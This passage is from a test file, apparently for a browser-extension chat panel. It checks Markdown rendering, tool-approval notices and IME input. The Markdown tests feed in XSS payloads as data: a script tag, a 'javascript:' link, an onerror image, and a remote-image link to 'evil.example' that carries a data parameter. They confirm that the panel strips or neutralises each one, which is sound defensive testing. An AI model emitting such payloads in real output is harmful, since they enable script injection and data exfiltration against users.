    expect(sent).not.toContainEqual({ type: 'SELECTION', selection: '' });
    expect(screen.queryByText(/^Page: Heron/)).not.toBeInTheDocument();
  });

  it("shows the panel's own notices as typed, not as Markdown", async () => {
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    await send('go');
    await worker({
      type: 'TOOL_PENDING',
      tool: { toolId: 't1', title: 'save __init__.py', body: 'b' },
    });
    await worker({ type: 'STEP_COMPLETE' });
    await act(async () => fireEvent.click(screen.getByRole('button', { name: 'Run' })));
    await worker({ type: 'TOOL_OUTPUT', output: '# not a heading\n* not a list' });
    expect(screen.getByText('Approved: save __init__.py')).toBeInTheDocument();
    expect(screen.getByText(/# not a heading/)).toHaveTextContent('* not a list');
    expect(document.querySelector('h1, strong, li')).toBeNull();
  });
});

describe('Markdown', () => {
  const reply = async (content: string) => {
    await worker({ type: 'REPLY', content });
    await worker({ type: 'STEP_COMPLETE' });
  };
  beforeEach(async () => {
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    await send('**mine** stays as typed');
  });

  it('renders an answer while it streams and when it is done', async () => {
    expect(screen.getByText('**mine** stays as typed')).toBeInTheDocument();
    await worker({ type: 'TOKEN', token: 'It is **bo' });
    await worker({ type: 'TOKEN', token: 'ld** and more' });
    expect(screen.getByText('bold').tagName).toBe('STRONG');

    const content =
      'It is **bold**\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n```python\nx = 1\ny = 2\nz = 3\n```\n';
    await reply(content);
    expect(screen.getByText('bold').tagName).toBe('STRONG');
    expect(screen.getByRole('table')).toHaveTextContent('1');
    expect(document.querySelector('pre code')).toHaveTextContent('x = 1 y = 2 z = 3');
    expect(document.body).not.toHaveTextContent('```');
  });

  it('starts over when a nested fence rewrites the opening line', async () => {
    await worker({ type: 'TOKEN', token: '```markdown\nbefore\n' });
    await worker({ type: 'TOKEN', token: '```python\nx = 1\n```\nafter\n' });
    await worker({ type: 'TOKEN', token: '```\nthe end of it' });
    expect(document.querySelectorAll('pre')).toHaveLength(1);
    expect(document.querySelector('pre')).toHaveTextContent('before ```python x = 1 ``` after');
  });

  it('shows HTML as code, without the live preview of the web UI', async () => {
    const html = '<script>alert(1)</script>\n<b>x</b>\n<i>y</i>';
    await reply('```html\n' + html + '\n```\n');
    expect(document.querySelector('pre code')).toHaveTextContent('<b>x</b>');
    expect(document.querySelector('iframe, script, pre b')).toBeNull();
    expect(screen.queryByRole('tab')).not.toBeInTheDocument();
  });

  it('loads no remote image and runs no script from an answer', async () => {
    await reply(
      '![x](https://evil.example/?d=1) [go](javascript:alert(1)) <img src=x onerror=alert(1)>'
    );
    expect(document.querySelector('img')).toBeNull();
    expect(screen.getByRole('button', { name: /remote image from evil/ })).toBeInTheDocument();
    expect(screen.getByText('go')).not.toHaveAttribute('href');
  });
});

it('does not send on the Enter that accepts an IME candidate', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  const input = screen.getByRole('textbox');
  fireEvent.change(input, { target: { value: 'こんにちは' } });

  fireEvent.keyDown(input, { key: 'Enter', isComposing: true });
  fireEvent.keyDown(input, { key: 'Enter', keyCode: 229 }); // WebKit
  expect(input).toHaveValue('こんにちは');

  await act(async () => void fireEvent.keyDown(input, { key: 'Enter', keyCode: 13 }));
  expect(input).toHaveValue('');
});
